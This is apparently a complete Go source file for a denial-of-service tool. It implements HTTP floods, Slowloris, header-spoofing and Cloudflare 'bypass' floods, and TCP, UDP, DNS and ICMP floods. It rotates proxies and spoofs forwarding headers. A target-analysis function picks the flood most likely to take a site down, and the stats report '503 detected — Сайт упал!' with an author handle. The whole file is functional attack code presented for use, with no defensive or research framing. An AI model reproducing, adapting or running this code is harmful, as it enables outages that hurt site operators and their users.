// engine.go
package main

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/binary"
	"fmt"
	"io"
	mrand "math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type AttackConfig struct {
	Target     string   `json:"target"`
	Method     string   `json:"method"`
	Threads    int      `json:"threads"`
	Duration   int      `json:"duration"`
	DelayMS    int      `json:"delay_ms"`
	PacketSize int      `json:"packet_size"`
	UserAgent  string   `json:"user_agent"`
	Subnet     string   `json:"subnet"`
	RPSLimit   int      `json:"rps_limit"`
	UseProxy   bool     `json:"use_proxy"`
	ProxyPool  []string `json:"proxy_pool,omitempty"`
}

type AttackStats struct {
	Running     bool   `json:"running"`
	Target      string `json:"target"`
	Method      string `json:"method"`
	Total       int64  `json:"total"`
	Success     int64  `json:"success"`
	Status403   int64  `json:"status_403"`
	Status503   int64  `json:"status_503"`
	Failed      int64  `json:"failed"`
	RPS         int64  `json:"rps"`
	BytesSent   int64  `json:"bytes_sent"`
	BytesRecv   int64  `json:"bytes_recv"`
	BytesPerSec int64  `json:"bytes_per_sec"`
	ElapsedSec  int64  `json:"elapsed_sec"`
	DurationSec int64  `json:"duration_sec"`
	Message     string `json:"message"`
}

type Counters struct {
	total     atomic.Int64
	success   atomic.Int64
	c403      atomic.Int64
	c503      atomic.Int64
	failed    atomic.Int64
	bytesSent atomic.Int64
	bytesRecv atomic.Int64
}

type Attack struct {
	cfg       AttackConfig
	cancel    context.CancelFunc
	stats     *Counters
	start     time.Time
	stopped   atomic.Bool
	wg        sync.WaitGroup
	lastMu    sync.Mutex
	lastTotal int64
	lastBytes int64
	lastTime  time.Time
}

var currentAttack atomic.Pointer[Attack]

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
	"Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
}

func randIP() string {
	return fmt.Sprintf("%d.%d.%d.%d", mrand.Intn(255)+1, mrand.Intn(255)+1, mrand.Intn(255)+1, mrand.Intn(255)+1)
}
func randUA() string { return userAgents[mrand.Intn(len(userAgents))] }

func parseL4Target(target string, defaultPort string) (string, string) {
	host, port := "", ""
	if strings.Contains(target, "://") {
		if u, err := url.Parse(target); err == nil {
			host = u.Hostname()
			port = u.Port()
		}
	} else {
		if h, p, err := net.SplitHostPort(target); err == nil {
			host, port = h, p
		} else {
			host = target
		}
	}
	if port == "" {
		port = defaultPort
	}
	return host, port
}

func expandL4Host(host, subnet string) string {
	ip := net.ParseIP(host)
	if ip == nil || ip.To4() == nil {
		return host
	}
	if subnet == "" || subnet == "/32" {
		return host
	}
	b := ip.To4()
	switch subnet {
	case "/24":
		b[3] = byte(mrand.Intn(254) + 1)
	case "/16":
		b[2] = byte(mrand.Intn(254) + 1)
		b[3] = byte(mrand.Intn(254) + 1)
	}
	return b.String()
}

type Limiter struct {
	rps     float64
	next    time.Time
	mu      sync.Mutex
	enabled bool
}

func NewLimiter(rps int) *Limiter {
	if rps <= 0 {
		return &Limiter{enabled: false}
	}
	return &Limiter{rps: float64(rps), next: time.Now(), enabled: true}
}

func (l *Limiter) Wait(ctx context.Context) bool {
	if !l.enabled {
		return true
	}
	l.mu.Lock()
	now := time.Now()
	if l.next.Before(now) {
		l.next = now
	}
	slot := l.next
	l.next = l.next.Add(time.Duration(float64(time.Second) / l.rps))
	l.mu.Unlock()
	if wait := time.Until(slot); wait > 0 {
		t := time.NewTimer(wait)
		defer t.Stop()
		select {
		case <-ctx.Done():
			return false
		case <-t.C:
		}
	}
	return true
}

func makeClient(proxy *url.URL, threads int) *http.Client {
	tr := &http.Transport{
		TLSClientConfig:     insecureTLS(),
		MaxIdleConns:        threads * 4,
		MaxIdleConnsPerHost: threads * 4,
		IdleConnTimeout:     30 * time.Second,
		DisableKeepAlives:   false,
	}
	if proxy != nil {
		tr.Proxy = http.ProxyURL(proxy)
	}
	return &http.Client{
		Transport: tr,
		Timeout:   2 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return nil
		},
	}
}

func StartAttack(cfg AttackConfig) error {
	if prev := currentAttack.Load(); prev != nil && prev.IsRunning() {
		return fmt.Errorf("attack already running")
	}
	if cfg.Target == "" {
		return fmt.Errorf("empty target")
	}
	if cfg.Threads <= 0 {
		cfg.Threads = 32
	}
	if cfg.Duration <= 0 {
		cfg.Duration = 60
	}
	if cfg.PacketSize <= 0 {
		cfg.PacketSize = 512
	}
	if cfg.Method == "" {
		cfg.Method = "http_flood"
	}

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(cfg.Duration)*time.Second)
	c := &Counters{}
	a := &Attack{
		cfg:      cfg,
		cancel:   cancel,
		stats:    c,
		start:    time.Now(),
		lastTime: time.Now(),
	}
	currentAttack.Store(a)

	lim := NewLimiter(cfg.RPSLimit)

	var pool []*url.URL
	if cfg.UseProxy {
		for _, p := range cfg.ProxyPool {
			if u, err := url.Parse(p); err == nil {
				pool = append(pool, u)
			}
		}
	}

	isL4 := strings.HasPrefix(cfg.Method, "tcp") || strings.HasPrefix(cfg.Method, "udp") ||
		strings.HasPrefix(cfg.Method, "dns") || strings.HasPrefix(cfg.Method, "icmp")

	for i := 0; i < cfg.Threads; i++ {
		a.wg.Add(1)
		go func(id int) {
			defer a.wg.Done()
			var proxy *url.URL
			if cfg.UseProxy && !isL4 && len(pool) > 0 {
				proxy = pool[id%len(pool)]
			}
			client := makeClient(proxy, cfg.Threads)
			dispatchWorker(ctx, client, cfg, c, lim, id)
		}(i)
	}
	return nil
}

func StopAttack() {
	if a := currentAttack.Load(); a != nil {
		a.stopped.Store(true)
		if a.cancel != nil {
			a.cancel()
		}
	}
}

func (a *Attack) IsRunning() bool {
	if a == nil || a.stats == nil {
		return false
	}
	if a.stopped.Load() {
		return false
	}
	return time.Since(a.start) < time.Duration(a.cfg.Duration)*time.Second
}

func dispatchWorker(ctx context.Context, client *http.Client, cfg AttackConfig, c *Counters, lim *Limiter, id int) {
	switch cfg.Method {
	case "http_flood":
		workerHTTPFlood(ctx, client, cfg, c, lim)
	case "http_bypass":
		workerHTTPBypass(ctx, client, cfg, c, lim)
	case "http_slowloris":
		workerSlowloris(ctx, cfg, c, lim)
	case "cloudflare_bypass":
		workerCloudflareBypass(ctx, client, cfg, c, lim)
	case "tcp_flood":
		workerTCPFlood(ctx, cfg, c, lim)
	case "udp_flood":
		workerUDPFlood(ctx, cfg, c, lim)
	case "dns_flood":
		workerDNSFlood(ctx, cfg, c, lim)
	case "icmp_flood":
		workerICMPFlood(ctx, cfg, c, lim)
	default:
		workerHTTPFlood(ctx, client, cfg, c, lim)
	}
}

func recordResp(resp *http.Response, err error, c *Counters) {
	c.total.Add(1)
	if err != nil {
		c.failed.Add(1)
		return
	}
	n, _ := io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	c.bytesRecv.Add(n)
	switch {
	case resp.StatusCode == 503:
		c.c503.Add(1)
	case resp.StatusCode == 403:
		c.c403.Add(1)
	case resp.StatusCode >= 200 && resp.StatusCode < 400:
		c.success.Add(1)
	default:
		c.failed.Add(1)
	}
}

func workerHTTPFlood(ctx context.Context, client *http.Client, cfg AttackConfig, c *Counters, lim *Limiter) {
	req, err := http.NewRequestWithContext(ctx, "GET", cfg.Target, nil)
	if err != nil {
		c.failed.Add(1)
		return
	}
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		req.Header.Set("User-Agent", randUA())
		c.bytesSent.Add(int64(len(cfg.Target) + 200))
		resp, err := client.Do(req)
		recordResp(resp, err, c)
		if cfg.DelayMS > 0 {
			select {
			case <-ctx.Done():
				return
			case <-time.After(time.Duration(cfg.DelayMS) * time.Millisecond):
			}
		}
	}
}

func workerHTTPBypass(ctx context.Context, client *http.Client, cfg AttackConfig, c *Counters, lim *Limiter) {
	paths := []string{"", "/", "/index.php", "/?random=", "/api", "/wp-admin/", "/login"}
	refs := []string{"https://www.google.com/", "https://yandex.ru/", "https://t.co/", cfg.Target}
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		u, err := url.Parse(cfg.Target)
		if err != nil {
			c.failed.Add(1)
			return
		}
		u.Path = u.Path + paths[mrand.Intn(len(paths))]
		u.RawQuery = fmt.Sprintf("_=%d", time.Now().UnixNano())
		req, err := http.NewRequestWithContext(ctx, "GET", u.String(), nil)
		if err != nil {
			c.failed.Add(1)
			continue
		}
		req.Header.Set("User-Agent", randUA())
		req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8")
		req.Header.Set("Accept-Language", "ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7")
		req.Header.Set("Referer", refs[mrand.Intn(len(refs))])
		req.Header.Set("X-Forwarded-For", randIP())
		req.Header.Set("CF-Connecting-IP", randIP())
		req.Header.Set("X-Real-IP", randIP())
		req.Header.Set("Sec-Fetch-Site", "same-origin")
		req.Header.Set("Sec-Fetch-Mode", "navigate")
		req.Header.Set("Sec-Fetch-User", "?1")
		req.Header.Set("Cookie", fmt.Sprintf("session=%d; cf_clearance=%d", mrand.Int63(), mrand.Int63()))
		c.bytesSent.Add(int64(len(u.String()) + 300))
		resp, err := client.Do(req)
		recordResp(resp, err, c)
		if cfg.DelayMS > 0 {
			select {
			case <-ctx.Done():
				return
			case <-time.After(time.Duration(cfg.DelayMS) * time.Millisecond):
			}
		}
	}
}

func workerSlowloris(ctx context.Context, cfg AttackConfig, c *Counters, lim *Limiter) {
	host, port := parseL4Target(cfg.Target, "80")
	if port == "80" && strings.HasPrefix(cfg.Target, "https://") {
		port = "443"
	}
	addr := net.JoinHostPort(host, port)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		dialer := &net.Dialer{Timeout: 5 * time.Second}
		conn, err := dialer.DialContext(ctx, "tcp", addr)
		c.total.Add(1)
		if err != nil {
			c.failed.Add(1)
			select {
			case <-ctx.Done():
				return
			case <-time.After(100 * time.Millisecond):
			}
			continue
		}
		var rw io.Writer = conn
		if strings.HasPrefix(cfg.Target, "https://") {
			tlsConn := tls.Client(conn, &tls.Config{InsecureSkipVerify: true, ServerName: host})
			if err := tlsConn.Handshake(); err != nil {
				conn.Close()
				c.failed.Add(1)
				continue
			}
			rw = tlsConn
		}
		n, _ := fmt.Fprintf(rw, "GET /%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n", mrand.Intn(999999), host, randUA())
		c.bytesSent.Add(int64(n))
		for i := 0; i < 100; i++ {
			select {
			case <-ctx.Done():
				conn.Close()
				return
			case <-time.After(100 * time.Millisecond):
			}
			n, err := fmt.Fprintf(rw, "X-Header-%d: %d\r\n", i, mrand.Int63())
			c.bytesSent.Add(int64(n))
			if err != nil {
				break
			}
		}
		c.success.Add(1)
		conn.Close()
	}
}

func workerCloudflareBypass(ctx context.Context, client *http.Client, cfg AttackConfig, c *Counters, lim *Limiter) {
	u, err := url.Parse(cfg.Target)
	if err != nil {
		c.failed.Add(1)
		return
	}
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		body := fmt.Sprintf(`{"q":%d}`, mrand.Int63())
		req, err := http.NewRequestWithContext(ctx, "POST", cfg.Target, strings.NewReader(body))
		if err != nil {
			c.failed.Add(1)
			continue
		}
		req.Header.Set("User-Agent", randUA())
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Accept", "application/json, text/plain, */*")
		req.Header.Set("X-Requested-With", "XMLHttpRequest")
		req.Header.Set("X-Forwarded-For", randIP())
		req.Header.Set("True-Client-IP", randIP())
		req.Header.Set("CF-Ray", fmt.Sprintf("%x-%s", mrand.Int63(), u.Hostname()))
		req.Header.Set("Origin", fmt.Sprintf("%s://%s", u.Scheme, u.Host))
		req.Header.Set("Referer", cfg.Target)
		req.Header.Set("Connection", "keep-alive")
		c.bytesSent.Add(int64(len(body) + 300))
		resp, err := client.Do(req)
		recordResp(resp, err, c)
		if cfg.DelayMS > 0 {
			select {
			case <-ctx.Done():
				return
			case <-time.After(time.Duration(cfg.DelayMS) * time.Millisecond):
			}
		}
	}
}

func workerTCPFlood(ctx context.Context, cfg AttackConfig, c *Counters, lim *Limiter) {
	host, port := parseL4Target(cfg.Target, "80")
	host = expandL4Host(host, cfg.Subnet)
	addr := net.JoinHostPort(host, port)
	payload := make([]byte, cfg.PacketSize)
	rand.Read(payload)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		dialer := &net.Dialer{Timeout: 3 * time.Second}
		conn, err := dialer.DialContext(ctx, "tcp", addr)
		c.total.Add(1)
		if err != nil {
			c.failed.Add(1)
			continue
		}
		conn.SetWriteDeadline(time.Now().Add(200 * time.Millisecond))
		n, err := conn.Write(payload)
		if err == nil {
			c.bytesSent.Add(int64(n))
			c.success.Add(1)
		} else {
			c.failed.Add(1)
		}
		conn.Close()
	}
}

func workerUDPFlood(ctx context.Context, cfg AttackConfig, c *Counters, lim *Limiter) {
	host, port := parseL4Target(cfg.Target, "80")
	host = expandL4Host(host, cfg.Subnet)
	addr, err := net.ResolveUDPAddr("udp", net.JoinHostPort(host, port))
	if err != nil {
		c.failed.Add(1)
		return
	}
	conn, err := net.DialUDP("udp", nil, addr)
	if err != nil {
		c.failed.Add(1)
		return
	}
	defer conn.Close()
	payload := make([]byte, cfg.PacketSize)
	rand.Read(payload)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		conn.SetWriteDeadline(time.Now().Add(200 * time.Millisecond))
		n, err := conn.Write(payload)
		c.total.Add(1)
		if err != nil {
			c.failed.Add(1)
		} else {
			c.bytesSent.Add(int64(n))
			c.success.Add(1)
		}
	}
}

func buildDNSQuery(name string) []byte {
	id := uint16(mrand.Intn(65535))
	buf := make([]byte, 12)
	binary.BigEndian.PutUint16(buf[0:2], id)
	binary.BigEndian.PutUint16(buf[2:4], 0x0100)
	binary.BigEndian.PutUint16(buf[4:6], 1)
	q := make([]byte, 0)
	for _, part := range strings.Split(name, ".") {
		q = append(q, byte(len(part)))
		q = append(q, []byte(part)...)
	}
	q = append(q, 0)
	q = append(q, 0, 1)
	q = append(q, 0, 1)
	return append(buf, q...)
}

func workerDNSFlood(ctx context.Context, cfg AttackConfig, c *Counters, lim *Limiter) {
	host, port := parseL4Target(cfg.Target, "53")
	host = expandL4Host(host, cfg.Subnet)
	addr, err := net.ResolveUDPAddr("udp", net.JoinHostPort(host, port))
	if err != nil {
		c.failed.Add(1)
		return
	}
	conn, err := net.DialUDP("udp", nil, addr)
	if err != nil {
		c.failed.Add(1)
		return
	}
	defer conn.Close()
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		q := buildDNSQuery(fmt.Sprintf("x%d.%s", mrand.Int63(), host))
		conn.SetWriteDeadline(time.Now().Add(200 * time.Millisecond))
		n, err := conn.Write(q)
		c.total.Add(1)
		if err != nil {
			c.failed.Add(1)
		} else {
			c.bytesSent.Add(int64(n))
			c.success.Add(1)
		}
	}
}

func workerICMPFlood(ctx context.Context, cfg AttackConfig, c *Counters, lim *Limiter) {
	host, _ := parseL4Target(cfg.Target, "0")
	host = expandL4Host(host, cfg.Subnet)
	ipAddr, err := net.ResolveIPAddr("ip4", host)
	if err != nil {
		c.failed.Add(1)
		return
	}
	conn, err := net.DialIP("ip4:icmp", nil, ipAddr)
	if err != nil {
		c.failed.Add(1)
		return
	}
	defer conn.Close()
	payload := make([]byte, cfg.PacketSize)
	rand.Read(payload)
	for seq := uint16(0); ; seq++ {
		select {
		case <-ctx.Done():
			return
		default:
		}
		if !lim.Wait(ctx) {
			return
		}
		msg := make([]byte, 8+len(payload))
		msg[0] = 8
		binary.BigEndian.PutUint16(msg[4:6], uint16(os.Getpid()&0xFFFF))
		binary.BigEndian.PutUint16(msg[6:8], seq)
		copy(msg[8:], payload)
		cs := checksum(msg)
		msg[2] = byte(cs >> 8)
		msg[3] = byte(cs)
		n, err := conn.Write(msg)
		c.total.Add(1)
		if err != nil {
			c.failed.Add(1)
		} else {
			c.bytesSent.Add(int64(n))
			c.success.Add(1)
		}
	}
}

func checksum(data []byte) uint16 {
	var s uint32
	for i := 0; i+1 < len(data); i += 2 {
		s += uint32(data[i])<<8 | uint32(data[i+1])
	}
	if len(data)%2 == 1 {
		s += uint32(data[len(data)-1]) << 8
	}
	for s>>16 != 0 {
		s = (s & 0xFFFF) + (s >> 16)
	}
	return ^uint16(s)
}

func CurrentStats() AttackStats {
	a := currentAttack.Load()
	if a == nil || a.stats == nil {
		return AttackStats{Running: false, Message: "idle"}
	}
	elapsed := int64(time.Since(a.start).Seconds())
	if elapsed < 1 {
		elapsed = 1
	}
	total := a.stats.total.Load()
	sent := a.stats.bytesSent.Load()
	recv := a.stats.bytesRecv.Load()

	var rps, bps int64
	a.lastMu.Lock()
	now := time.Now()
	dt := now.Sub(a.lastTime).Seconds()
	if dt >= 0.2 {
		rps = int64(float64(total-a.lastTotal) / dt)
		bps = int64(float64((sent+recv)-a.lastBytes) / dt)
		a.lastTotal = total
		a.lastBytes = sent + recv
		a.lastTime = now
	} else {
		rps = int64(float64(total) / float64(elapsed))
		bps = int64(float64(sent+recv) / float64(elapsed))
	}
	a.lastMu.Unlock()

	msg := "running"
	if !a.IsRunning() {
		msg = "finished"
	}
	if a.stats.c503.Load() > 0 {
		msg = "503 detected — Сайт упал! by: @desolateos"
	}
	return AttackStats{
		Running:     a.IsRunning(),
		Target:      a.cfg.Target,
		Method:      a.cfg.Method,
		Total:       total,
		Success:     a.stats.success.Load(),
		Status403:   a.stats.c403.Load(),
		Status503:   a.stats.c503.Load(),
		Failed:      a.stats.failed.Load(),
		RPS:         rps,
		BytesSent:   sent,
		BytesRecv:   recv,
		BytesPerSec: bps,
		ElapsedSec:  elapsed,
		DurationSec: int64(a.cfg.Duration),
		Message:     msg,
	}
}

type AnalyzeResult struct {
	OK          bool   `json:"ok"`
	Scheme      string `json:"scheme"`
	Status      int    `json:"status"`
	Server      string `json:"server"`
	CDN         string `json:"cdn"`
	HTTPVersion string `json:"http_version"`
	Recommend   string `json:"recommend"`
	Reason      string `json:"reason"`
	LatencyMS   int64  `json:"latency_ms"`
	Error       string `json:"error,omitempty"`
}

func AnalyzeTarget(target string) AnalyzeResult {
	if !strings.Contains(target, "://") {
		target = "http://" + target
	}
	tr := &http.Transport{TLSClientConfig: insecureTLS()}
	client := &http.Client{Transport: tr, Timeout: 5 * time.Second}
	start := time.Now()
	resp, err := client.Get(target)
	lat := time.Since(start).Milliseconds()
	if err != nil {
		return AnalyzeResult{OK: false, Error: err.Error()}
	}
	defer resp.Body.Close()
	server := resp.Header.Get("Server")
	cf := resp.Header.Get("CF-Ray")
	cdn := ""
	if cf != "" || strings.Contains(strings.ToLower(server), "cloudflare") {
		cdn = "cloudflare"
	}
	scheme := "http"
	if strings.HasPrefix(target, "https://") {
		scheme = "https"
	}
	recommend := "http_flood"
	reason := "обычный HTTP-флуд: сервер отвечает быстро, защиты не видно"
	if cdn == "cloudflare" {
		recommend = "cloudflare_bypass"
		reason = "обнаружен Cloudflare (CF-Ray / Server), нужен обход"
	} else if resp.StatusCode == 403 {
		recommend = "http_bypass"
		reason = "сервер вернул 403 — есть фильтрация, нужен bypass с подменой заголовков"
	} else if lat > 1500 {
		recommend = "http_slowloris"
		reason = "высокая задержка ответа — Slowloris будет эффективнее"
	}
	return AnalyzeResult{
		OK: true, Scheme: scheme, Status: resp.StatusCode, Server: server,
		CDN: cdn, HTTPVersion: resp.Proto, Recommend: recommend, Reason: reason, LatencyMS: lat,
	}
}
